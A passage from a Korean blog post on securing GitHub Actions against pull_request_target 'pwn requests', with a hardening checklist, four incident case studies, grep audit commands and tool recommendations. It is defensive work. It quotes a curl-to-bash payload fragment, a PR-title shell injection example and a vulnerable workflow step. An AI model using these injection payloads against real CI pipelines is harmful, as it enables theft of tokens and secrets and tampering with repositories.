- **artifact는 코드가 아니라 데이터로만 다룬다**: PR 번호, 커버리지 수치, 실패한 테스트 이름처럼 읽기만 하는 값은 괜찮습니다. 포크에서 빌드한 바이너리·스크립트·패키지, `package.json`의 `postinstall` 같은 것은 권한 있는 워크플로에서 절대 실행하지 않습니다. 압축 해제 위치를 `${{ runner.temp }}`로 두는 것도 워크플로 작업 디렉터리에 실행 가능한 파일이 섞이지 않게 하려는 것입니다.
- **PR 번호를 검증한다**: artifact의 값은 공격자가 바꿀 수 있습니다. 정수인지 확인하고, 가능하면 `github.rest.pulls.list`로 `workflow_run.head_sha`와 base 브랜치가 맞는 PR을 API에서 찾는 편이 더 안전합니다.
- **`workflow_run`의 입력도 신뢰하지 않는다**: `github.event.workflow_run.head_branch`나 `head_commit.message`는 공격자가 유발한 워크플로의 값입니다. `run:`이나 `script:`에 `${{ }}`로 넣지 말고 `env:`로 넘깁니다.
- **`workflow_run` 워크플로는 default branch에 있어야 실행된다**: 그 외 브랜치에만 있는 변경은 트리거되지 않습니다. 또 `workflow_run`은 3단계를 넘는 연쇄를 만들 수 없습니다.
- **권한을 최소화한다**: artifact를 내려받으려면 `actions: read`, PR에 쓰려면 `pull-requests: write`면 충분합니다. `contents: write`는 정말 필요할 때만 붙입니다.

### 4.4 pull_request_target을 유지할 때의 하드닝 체크리스트

아래 표는 `pull_request_target`을 꼭 써야 할 때의 최소 조치입니다. "적용" 칸의 항목을 하나라도 놓치면 1장의 위험으로 돌아갑니다.

| 항목 | 설정 | 이유 |
| --- | --- | --- |
| 워크플로 권한 | 최상단 `permissions: {}`, 잡마다 필요한 스코프만 | `pull_request_target`은 `permissions` 미지정 시 쓰기 토큰을 준다 |
| 체크아웃 | 스텝을 아예 두지 않는다. 필요하면 default branch만, `ref:`와 `repository:`를 PR 값으로 덮지 않는다. `persist-credentials: false` | 포크 head 체크아웃과 실행이 pwn request의 본체다 |
| `allow-unsafe-pr-checkout` | 쓰지 않는다. 써야 하면 코드를 실행하지 않는다는 전제로만, `path`를 workspace 밖에 둔다 | 옵트아웃 입력은 사고를 탐지 가능하게 이름 붙여 둔 것이다 |
| 표현식 | PR 유래 값은 `env:`로만. `run:`과 `script:` 안에 `${{ }}` 금지 | 템플릿 치환이 셸·JS 문법을 깬다 |
| `GITHUB_ENV`·`GITHUB_PATH` | 수정하지 않는다. 필요하면 리터럴·신뢰된 값만. 스텝 간 전달은 `GITHUB_OUTPUT` | 줄바꿈 주입으로 `LD_PRELOAD`·`PATH`를 조작할 수 있다 |
| 브랜치 필터 | `on: pull_request_target: branches: [main]`처럼 대상 브랜치를 제한 | 워크플로는 PR 대상 브랜치의 버전으로 실행된다. 오래된 브랜치에 남은 취약 버전이 다시 쓰인다(Nx) |
| 저장소 확인 | 잡에 `if: github.repository == 'my-org/my-repo'` | 포크 저장소에서 같은 워크플로가 실행되는 것을 막는다 |
| 캐시 | `actions/cache/restore`로 복원만. `cache-mode: write` 금지 | 캐시 포이즈닝 경로를 열지 않는다 |
| 러너 | GitHub-hosted 또는 격리된 일회성 self-hosted. 상시 self-hosted 러너에 권한 있는 워크플로를 돌리지 않는다 | 승인 정책은 compute 보호용이지 코드 실행 보호가 아니다 |
| 저장소 정책 | Settings의 Actions > Policies에서 event 규칙으로 `pull_request_target`을 특정 워크플로 파일에만 허용, actor 규칙 검토 | GitHub 기본 정책은 공개 저장소만 막는다. 비공개 저장소는 직접 정해야 한다 |
| secrets | 환경 시크릿과 required reviewers, 조직 시크릿 범위 축소, 주기적 회전 | 실행된 코드는 잡에 준 시크릿을 모두 읽을 수 있다 |
| 서드파티 액션 | 전체 커밋 SHA 고정 또는 dependency lockfile | 권한 있는 잡에 쓰이는 액션의 태그가 바뀌면 같은 권한을 그대로 넘겨준다 |

브랜치 필터는 특히 놓치기 쉽습니다. `pull_request_target`에서 `branches` 필터는 PR의 **대상(base)** 브랜치에 적용됩니다. PR의 head 브랜치 이름으로 거르고 싶다면 잡의 `if:`에서 `github.head_ref`를 씁니다. Nx 사고의 조사 결과가 보여 준 핵심도 이것입니다. 취약 워크플로를 `master`에서 되돌린 뒤에도, 공격자는 그 변경이 반영되지 않은 오래된 브랜치를 대상으로 PR을 열어 취약한 버전의 워크플로를 실행시켰습니다. 그래서 브랜치 필터로 대상 브랜치를 좁히고, 오래된 브랜치에서 같은 워크플로가 돌지 않게 하는 조치가 함께 필요합니다.

---
## 5. 실제 사고로 읽는 공격 체인

문서만으로는 감이 오지 않을 수 있어, 공개된 사고 네 건을 같은 틀로 정리했습니다. 네 건 모두 "권한 있는 트리거"와 "공격자가 정한 문자열이 코드로 흐르거나 포크 코드가 실행됨"이 겹쳤고, 그 결과 토큰·시크릿·게시 권한이 넘어갔습니다.

| 시기 | 대상 | 결함 | 결과 |
| --- | --- | --- | --- |
| 2025-04 | Grafana (`grafana/grafana`) | `pull_request_target` 워크플로에서 브랜치 이름이 JavaScript 리터럴로 치환 | GitHub App 시크릿 노출, 봇 토큰으로 다른 워크플로 디스패치와 악성 워크플로 푸시 |
| 2025-08 | Nx (`nrwl/nx`) | `pull_request_target` + PR 제목을 `echo`에 치환한 셸 인젝션 + 저장소 기본값이던 read/write 토큰 | `publish.yml`을 악성 커밋에 대해 실행시켜 NPM 토큰 탈취, 악성 npm 패키지 게시 |
| 2026-03 | kubernetes-el | `pull_request_target` + `ref: github.event.pull_request.head.sha` 체크아웃 + `make build` | 메모리 덤프로 쓰기 `GITHUB_TOKEN`과 시크릿 탈취, `master`에 파괴적 커밋 4개 푸시 |
| 2026-03~04 | 공개 저장소 다수 (prt-scan) | `pull_request_target` 환경에서 포크 코드를 실행하는 CI | 계정 6개에서 500건 넘는 악성 PR, 450여 시도 중 성공률 10% 미만 추정, npm 패키지 2개 이상 오염 |

### 5.1 Grafana (2025년 4월): 체크아웃 없이 브랜치 이름만으로

Grafana Labs는 2025-04-26에 공개 저장소의 GitHub Actions 워크플로 취약점으로 보안 사고가 발생했다고 알렸고, 2025-05-16 사후 분석에서 경위를 정리했습니다. 취약 워크플로 `pr-patch-check-event.yml`은 `pull_request_target`으로 트리거되면서 `tibdex/github-app-token` 류의 액션으로 GitHub App 토큰을 만들고, 그 토큰으로 다른 저장소의 워크플로를 디스패치했습니다. 이 워크플로는 시크릿 `GRAFANA_DELIVERY_BOT_APP_ID`와 `GRAFANA_DELIVERY_BOT_APP_PEM`을 사용했으므로, 포크 PR에서도 두 값이 잡에 준비됐습니다.

공격자는 브랜치 이름을 조작해 JavaScript 문자열 리터럴을 탈출했고, StepSecurity 분석에 따르면 `('child_process').exec('curl$(IFS)-pathtofile$(IFS)bash')` 같은 형태로 원격 스크립트를 실행해 환경 변수의 자격 증명을 빼냈습니다. 그 뒤 봇 토큰으로 `grafana/grafana`에 악성 워크플로(`hrgqavynjp`)를 푸시해 시크릿을 모아 암호화한 뒤 artifact로 올리려 했습니다. Grafana는 조사 결과 코드 변조, 운영 시스템 무단 접근, 고객 데이터 노출은 없었다고 밝혔고, 이후 Zizmor·TruffleHog·Gato-X를 CI에 의무화했습니다. 포크 코드를 체크아웃한 적이 없다는 점이 이 사고의 핵심입니다. 문자열 하나가 코드가 되면 체크아웃 보호는 아무 역할도 하지 못합니다.

### 5.2 Nx (2025년 8월): PR 제목과 오래된 대상 브랜치

Nx 팀의 공개 권고(GHSA-cxm3-wv7p-598c)에 따르면, 2025-08-21에 머지된 PR 제목 검증 워크플로가 두 가지 결함을 갖고 있었습니다.

```yaml
# 권고에 실린 취약 스텝과 트리거
on:
  pull_request_target:
    types: [opened, edited, synchronize, reopened]

# ...
- name: Validate PR title
  run: |
    echo "Validating PR title: ${{ github.event.pull_request.title }}"
```

첫째는 셸 인젝션이었습니다. PR 제목에 `$(echo "You've been compromised")` 같은 값을 넣으면 워크플로 안에서 실행됩니다. 둘째는 `pull_request_target`이 기본으로 주는 read/write `GITHUB_TOKEN`이었습니다. 저장소에는 GitHub이 2023년 2월 새 저장소 기본값을 읽기 전용으로 바꾸기 전의 "Read and write permissions" 설정이 그대로 남아 있었습니다. 팀은 이 워크플로 자체에는 secrets가 없어서 괜찮다고 생각했지만, 탈취한 토큰으로 `workflow_dispatch`가 걸린 `publish.yml`을 악성 커밋에 대해 API로 실행시켰고, 그 워크플로에 있던 `NPM_TOKEN`이 공격자 webhook으로 나갔습니다. 그 토큰으로 `nx`를 포함한 악성 버전들이 npm에 게시됐습니다.

복구 과정에서 드러난 함정이 대상 브랜치입니다. 팀은 2025-08-22에 취약 워크플로를 `master`에서 되돌렸지만, `pull_request_target`은 PR이 대상으로 삼은 브랜치에 있는 워크플로 버전을 실행합니다. 공격자는 취약 워크플로가 아직 남아 있는 오래된 브랜치를 대상으로 PR을 보내 다시 exploit했습니다. 이후 Nx는 npm 배포를 Trusted Publishers(OIDC)로 옮기고 토큰을 없앴으며, 모든 시크릿을 회전하고, 오래된 브랜치를 rebase하고, 외부 기여자 워크플로에 승인을 요구하도록 바꿨습니다. 다만 3.4절에서 본 것처럼 승인 설정은 `pull_request_target` 자체를 막지 않으므로, 같은 구조를 남겨 둔 채 승인 설정만 켜는 것으로는 이 사고를 막을 수 없습니다.

### 5.3 kubernetes-el (2026년 3월): 전형적인 pwn request

StepSecurity가 2026-03-09에 공개한 사례입니다. `kubernetes-el/kubernetes-el`의 CI 워크플로는 `pull_request_target`으로 트리거되면서 체크아웃 스텝에 `ref: ${{ github.event.pull_request.head.sha }}`를 썼고, 이어서 `make build`를 실행했습니다. 공개된 지 하루 된 계정 `quicktrinny`가 포크에서 `Makefile`의 `build` 타깃을 악성 스크립트 실행으로 바꾸고 PR #382("ci: add test")를 열었습니다.

공격자는 커밋 6개를 거치며 페이로드를 다듬었습니다. 처음에는 Gist에 있던 메모리 덤프 스크립트로 `ghs_` 접두사 `GITHUB_TOKEN`을 찾아 webhook.site로 보냈고, 이후에는 Cacheract라는 메모리 덤프 도구로 `{"value":"...","isSecret":true}` 패턴의 시크릿 전체를 긁어 업로드했습니다. 탈취한 쓰기 토큰으로 `master`에 커밋 4개를 직접 푸시했습니다. README를 바꿔 치우고, `kubernetes.el`을 `rm -rf /` 계열 명령으로 바꿔 넣고, 저장소 파일 대부분을 삭제했습니다. 커밋 작성자는 토큰의 주인을 따라 `github-actions[bot]`으로 찍혔습니다. 패키지는 MELPA에서 제거됐습니다.

이 사고는 1.2절의 `actions/checkout` 보호가 정확히 겨냥하는 모양입니다. 2026-07 이후의 `actions/checkout`이라면 포크 PR의 head SHA를 `pull_request_target`에서 체크아웃하려 할 때 `allow-unsafe-pr-checkout: true`를 명시하지 않은 이상 실패합니다. 다만 그 보호가 없던 시기였고, 보호가 생긴 뒤에도 `git fetch`나 `gh pr checkout`으로 직접 가져오는 워크플로는 별개입니다.

### 5.4 prt-scan 캠페인 (2026년 3월~4월): 자동화된 대량 탐색

Wiz Research가 2026-04-04에 정리한 캠페인입니다. 2026-04-02에 공개적으로 알려진 계정 `ezmtebo`는 26시간 동안 475건이 넘는 악성 PR을 열었고, Wiz는 같은 행위자의 활동을 2026-03-11까지 거슬러 올라가 6개 계정, 500건이 넘는 PR로 집계했습니다. 수법은 단순합니다. `pull_request_target`을 쓰는 저장소를 찾아 포크한 뒤 `prt-scan-` 접두사 브랜치를 만들고, CI에서 실행되는 파일(`conftest.py`, `package.json`, `Makefile`, `build.rs`, composite `action.yml`)에 페이로드를 심고, "ci: update build configuration" 같은 평범한 제목으로 PR을 엽니다. 실행되면 `GITHUB_TOKEN`과 시크릿을 환경 변수에서 긁고, 클라우드 메타데이터 엔드포인트를 탐색하고, 로그 마커와 PR 코멘트로 빼돌립니다.

Wiz는 450건이 넘는 시도 중 성공률이 10% 미만으로 추정된다고 했고, 대형 프로젝트 다수는 차단했지만 서로 다른 두 npm 패키지(총 106개 버전)가 실제로 오염됐다고 밝혔습니다. 이 캠페인은 "권한 있는 트리거에서 fork 코드를 실행하는 설정"이 여전히 넓게 퍼져 있다는 점과, 공격이 사람 손이 아니라 자동화로 대량 반복된다는 점을 보여 줍니다.

> 네 사고의 공통점은 셋이다. 권한 있는 트리거를 썼고, 공격자가 정한 문자열이 코드로 흐르거나 포크 코드가 실행됐으며, 토큰과 시크릿이 최소 권한이 아니었다. Grafana와 Nx는 `env:` 전달만 했어도, kubernetes-el은 `actions/checkout` v7과 `permissions: {}`만 했어도 막혔을 모양이다.

## 6. 점검 절차: 저장소에서 30분 만에 확인하기

### 6.1 grep으로 후보 줄이기

먼저 저장소에서 권한 있는 트리거와 위험한 패턴을 찾습니다.

```bash
# 1) 권한 있는 트리거를 쓰는 워크플로 찾기
git grep -nE 'pull_request_target|workflow_run|issue_comment' -- .github/workflows

# 2) PR 유래 컨텍스트가 코드 자리로 갈 수 있는지 찾기
git grep -nE 'github\.(head_ref|event\.(pull_request|issue|comment|review|review_comment|commits|head_commit|pages|workflow_run))' -- .github/workflows

# 3) 포크 코드를 가져오는 체크아웃·명령 찾기
git grep -nE 'pull_request\.head\.(sha|ref|repo)|refs/pull/|gh pr checkout|git fetch' -- .github/workflows

# 4) 환경 파일을 직접 쓰는 곳 찾기
git grep -nE 'GITHUB_ENV|GITHUB_PATH' -- .github/workflows
```

grep은 후보를 줄이는 용도입니다. 걸린 줄이 `env:` 값인지 `run:`·`script:` 본문인지, 체크아웃이 있는지, `permissions`가 선언돼 있는지는 해당 파일을 열어 확인해야 합니다. `${{ }}`가 `with:`의 입력으로만 쓰였더라도, 그 액션이 입력을 셸에 넘기는지까지 봐야 합니다.

### 6.2 정적 분석 도구로 코드 자리 치환 찾기

| 도구 | 확인하는 것 | 참고 |
| --- | --- | --- |
| CodeQL (GitHub Actions) | `actions/code-injection`, `actions/untrusted-checkout`(privileged·non-privileged), `actions/untrusted-checkout-toctou`, `actions/envvar-injection`, `actions/envpath-injection`, `actions/artifact-poisoning`, 캐시 포이즈닝, 과도한 시크릿 노출, 권한 미선언 | code scanning의 default setup으로 켤 수 있고, `security-extended`에서 더 많은 쿼리가 돈다 |
| zizmor | `template-injection`, `dangerous-triggers`(`pull_request_target`·`workflow_run`·`issue_comment`), `excessive-permissions`, `artipacked`, `github-env`, `cache-poisoning`, `unpinned-uses`, `bot-conditions` | 정적 분석 도구. `zizmor .github/workflows`처럼 실행 |
| Gato-X | 조직·저장소 단위로 취약한 워크플로와 pwn request 후보를 탐색 | Grafana가 사고 후 도입을 의무화 |
| actionlint | 워크플로 문법, 표현식 타입, shellcheck 연동 | 인젝션 판별 도구는 아니므로 보조로 사용 |
| OSSF Scorecard | `Dangerous-Workflow` 체크로 위험한 코드 실행 패턴 점검 | 저장소 전체 보안 점수의 한 항목 |

zizmor의 `dangerous-triggers` 감사는 `pull_request_target`·`workflow_run`·`issue_comment`를 "근본적으로 다루기 어려운 트리거"로 분류하고, 이 트리거를 쓰면서 PR 코드를 실행하지 않는다고 주장하는 워크플로도 `xargs` 같은 인자 주입, `LD_PRELOAD` 같은 환경 주입, 로컬 파일 참조로 코드 실행이 가능하다고 경고합니다. 즉 "체크아웃은 안 했으니 괜찮다"보다 한 단계 더 보수적으로 봅니다.

### 6.3 저장소 설정에서 확인할 것

- Settings > Actions > General > Workflow permissions: "Read and write permissions"로 돼 있지 않은지, "Allow GitHub Actions to create and approve pull requests"가 꺼져 있는지 봅니다. 2023년 2월 이전에 만든 저장소는 read/write 기본값이 남아 있을 수 있습니다(Nx 사례).
- Approval for running fork pull request workflows from contributors: 이 설정이 `pull_request_target`을 막지 않는다는 점을 다시 확인합니다. 이 설정은 `pull_request` 중심의 compute 남용을 막는 장치입니다.
- Settings > Actions > Policies: event 규칙으로 `pull_request_target`을 허용하되 특정 워크플로 파일만 허용할 수 있고, actor 규칙으로 실행 주체를 좁힐 수 있습니다. 정책은 evaluate 모드로 먼저 돌려 Policy insights에서 막힐 실행을 확인한 뒤 집행으로 바꿉니다. enterprise·organization·repository 수준에서 겹쳐 적용됩니다.
- Environments: 배포 시크릿은 environment 시크릿과 required reviewers로 보호합니다. 리뷰어 승인이 있어야 잡이 environment 시크릿을 받습니다.
- Actions permissions: 허용할 액션을 제한하고 "Require actions to be pinned to a full-length commit SHA"를 켤 수 있으며, dependency lockfile과 함께 쓰면 잠긴 SHA로 검사합니다.
- Secrets: 조직 시크릿이 필요한 저장소에만 공유되는지, 오래된 시크릿이 남아 있지 않은지 주기적으로 회전합니다.

## 7. 자주 하는 오해와 한계

| 오해 | 실제 |
| --- | --- |
| `permissions`를 읽기 전용으로 두면 시크릿도 안전하다 | `permissions`는 `GITHUB_TOKEN` 스코프만 제한한다. 워크플로가 참조하는 repository·organization 시크릿은 그대로 잡에 준비되고, 실행된 코드가 환경 변수와 메모리에서 읽는다 |
| 체크아웃만 안 하면 안전하다 | 스크립트 인젝션은 체크아웃 없이 성립한다. `GITHUB_ENV` 주입, 액션 `with:` 입력, self-hosted 러너도 별도 경로다 |
| 이제 `actions/checkout`이 알아서 막아 준다 | 포크 PR의 head·merge ref를 `actions/checkout`으로 가져오는 경우만 막는다. `git fetch`·`gh pr checkout`·artifact·다른 저장소는 커버하지 않고, SHA 고정 구버전은 백포트 대상이 아니다. 스크립트 인젝션은 그대로다 |
| 공개 저장소는 이제 기본 차단되니 신경 쓸 필요 없다 | 2026-12-02 집행의 기본 정책은 공개 저장소(GitHub Free·Team·Enterprise Cloud)에서 기존 applicable event policy가 없을 때만 적용된다. 비공개·internal 저장소와 GitHub Enterprise Server는 그대로 실행된다 |
| 승인 게이트를 켰으니 포크 PR은 승인 후에만 돈다 | `pull_request_target`은 승인 설정과 무관하게 항상 실행된다. 라벨 승인은 승인 후 커밋 푸시 경쟁 조건이 있다 |
| `workflow_run`으로 나누면 무조건 안전하다 | artifact는 신뢰할 수 없는 데이터다. 그 안의 바이너리·스크립트를 실행하면 pwn request가 그대로 재현된다. `workflow_run` 컨텍스트 필드도 공격자 영향을 받고, 워크플로가 default branch에 있어야 트리거되며 3단계를 넘는 연쇄는 없다 |
| PR 제목만 이스케이프하면 된다 | 셸·JavaScript·PowerShell·각 액션 입력마다 인용 규칙이 달라 조합이 어긋나기 쉽다. 템플릿에 넣지 않고 `env:`로 데이터로 넘기는 것이 원칙이다 |

이 글에서 인용한 문서와 기본값은 2027-01-02 기준입니다. GitHub은 2026년 한 해 동안 `pull_request_target` 기본 차단, `actions/checkout`의 체크아웃 거부, 캐시 읽기 전용, `cache-mode`처럼 기본값을 크게 바꿨으므로, 실제 저장소를 점검할 때는 해당 changelog와 문서를 다시 확인해야 합니다. 필자가 실제 저장소를 대상으로 공격을 재현하거나 탐지 도구의 검출률을 측정한 것은 아니며, 사고 수치와 경위는 각 발표 기관의 보고서를 그대로 인용한 것입니다.

## 8. 참고 문서

- [GitHub Docs, Securely using pull_request_target](https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target): 위험, 기본 event policy, 하드닝, `allow-unsafe-pr-checkout` 옵트아웃
- [GitHub Docs, Script injections](https://docs.github.com/en/actions/concepts/security/script-injections): 취약 컨텍스트 목록, PR 제목 인젝션 예시, 브랜치 이름 예시
- [GitHub Docs, Secure use reference](https://docs.github.com/en/actions/reference/security/secure-use): 시크릿 취급, 환경 변수 전달, untrusted checkout 완화
- [GitHub Docs, Events that trigger workflows](https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows): `pull_request`, `pull_request_target`, `workflow_run`의 컨텍스트와 경고
- [GitHub Docs, Workflow syntax for GitHub Actions](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax): `permissions` 기본값과 `pull_request_target`의 토큰 권한
- [GitHub Docs, Contexts reference](https://docs.github.com/en/actions/reference/workflows-and-actions/contexts): `github.head_ref`, `github.base_ref`, `github.event`
- [GitHub Docs, Dependency caching reference](https://docs.github.com/en/actions/reference/workflows-and-actions/dependency-caching): low-trust 트리거의 캐시 읽기 전용과 `cache-mode`
- [GitHub Docs, About Actions policies](https://docs.github.com/en/actions/concepts/about-actions-policies): workflow execution protections, 기본 `pull_request_target` 차단
- [GitHub Docs, Governing execution of GitHub Actions workflows](https://docs.github.com/en/actions/how-tos/administer/control-workflow-execution): event·actor 규칙, evaluate 모드, Policy insights
- [GitHub Docs, Managing GitHub Actions settings for a repository](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/enabling-features-for-your-repository/managing-github-actions-settings-for-a-repository): 포크 승인 설정, Workflow permissions
- [GitHub Docs, Approving workflow runs from forks](https://docs.github.com/en/actions/how-tos/manage-workflow-runs/approve-runs-from-forks): 승인 절차
- [GitHub Docs, Dependabot on GitHub Actions](https://docs.github.com/en/code-security/reference/supply-chain-security/dependabot-on-actions): Dependabot PR의 read-only 토큰과 시크릿 제한
- [GitHub Docs, GitHub Actions queries for CodeQL analysis](https://docs.github.com/en/code-security/reference/code-scanning/codeql/codeql-queries/actions-built-in-queries): CodeQL GitHub Actions 쿼리 목록
- [GitHub Changelog, Safer pull_request_target defaults for GitHub Actions checkout](https://github.blog/changelog/2026-06-18-safer-pull_request_target-defaults-for-github-actions-checkout/): v7 GA, 백포트 일정, 거부 조건과 옵트아웃
- [GitHub Changelog, Workflow execution protections in GitHub Actions generally available](https://github.blog/changelog/2026-09-17-workflow-execution-protections-in-github-actions-generally-available/): 정식 출시와 기본 규칙
- [GitHub Changelog, pull_request_target blocked by default December 2](https://github.blog/changelog/2026-11-02-pull_request_target-blocked-by-default-december-2/): 집행 일정과 brownout
- [GitHub Changelog, pull_request_target enforcement begins December 2](https://github.blog/changelog/2026-12-02-github-actions-will-block-pull-request-target-by-default-in-affected-public-repo/): 집행 시작 안내
- [actions/checkout 소스, unsafe-pr-checkout-helper.ts](https://github.com/actions/checkout/blob/main/src/unsafe-pr-checkout-helper.ts): 거부 조건 구현
- [actions/checkout Releases](https://github.com/actions/checkout/releases): v6.1.0 백포트와 v7 릴리스
- [actions/github-script README](https://github.com/actions/github-script): `script`의 표현식 평가 경고와 `env` 전달 권장
- [GitHub Security Lab, Preventing pwn requests](https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/): 두 워크플로 패턴, 라벨 승인 경쟁 조건, `persist-credentials`
- [GitHub Security Lab, GHSL-2024-177 Litestar](https://securitylab.github.com/advisories/GHSL-2024-177_Litestar/): `workflow_run` artifact와 `GITHUB_ENV` `LD_PRELOAD` 주입
- [CVE-2024-42370](https://www.cve.org/CVERecord?id=CVE-2024-42370): Litestar 환경 변수 주입 기록
- [zizmor, Audit Rules](https://docs.zizmor.sh/audits/): `template-injection`, `dangerous-triggers`, `excessive-permissions`, `artipacked`, `github-env`, `cache-poisoning`
- [CodeQL query help for GitHub Actions](https://codeql.github.com/codeql-query-help/actions/): GitHub Actions 쿼리 문서
- [Grafana Labs, post-incident review](https://grafana.com/blog/grafana-security-update-post-incident-review-for-github-workflow-vulnerability-and-whats-next/): 2025-04 사고 경위와 후속 조치
- [StepSecurity, Grafana GitHub Actions Security Incident](https://www.stepsecurity.io/blog/grafana-github-actions-security-incident): 취약 워크플로와 브랜치 이름 인젝션 분석
- [Nx, GHSA-cxm3-wv7p-598c](https://github.com/nrwl/nx/security/advisories/GHSA-cxm3-wv7p-598c): 취약 워크플로, 대상 브랜치 문제, 타임라인
- [Nx Blog, S1ngularity postmortem](https://nx.dev/blog/s1ngularity-postmortem): 공격 체인과 후속 조치
- [Socket, Nx investigation](https://socket.dev/blog/nx-supply-chain-attack-investigation-github-actions-workflow-exploit): NPM 토큰 탈취 경로와 Trusted Publishers 전환
- [StepSecurity, kubernetes-el Compromised](https://www.stepsecurity.io/blog/kubernetes-el-compromised-how-a-pwn-request-exploited-a-popular-emacs-package): pwn request와 메모리 덤프
- [Wiz, prt-scan Supply Chain Campaign](https://www.wiz.io/blog/six-accounts-one-actor-inside-the-prt-scan-supply-chain-campaign): 6개 계정, 6개 파동, 성공률과 npm 오염
- [보안 심화, HTTP 요청 밀수(Request Smuggling)](https://find-marshmello.tistory.com/303)
- [보안 심화, Spring Boot Actuator 노출 점검](https://find-marshmello.tistory.com/315)
- [백엔드 심화, 재시도 폭주와 서킷 브레이커](https://find-marshmello.tistory.com/321)
- [DevOps 심화, Argo CD와 GitOps 드리프트 감지](https://find-marshmello.tistory.com/307)
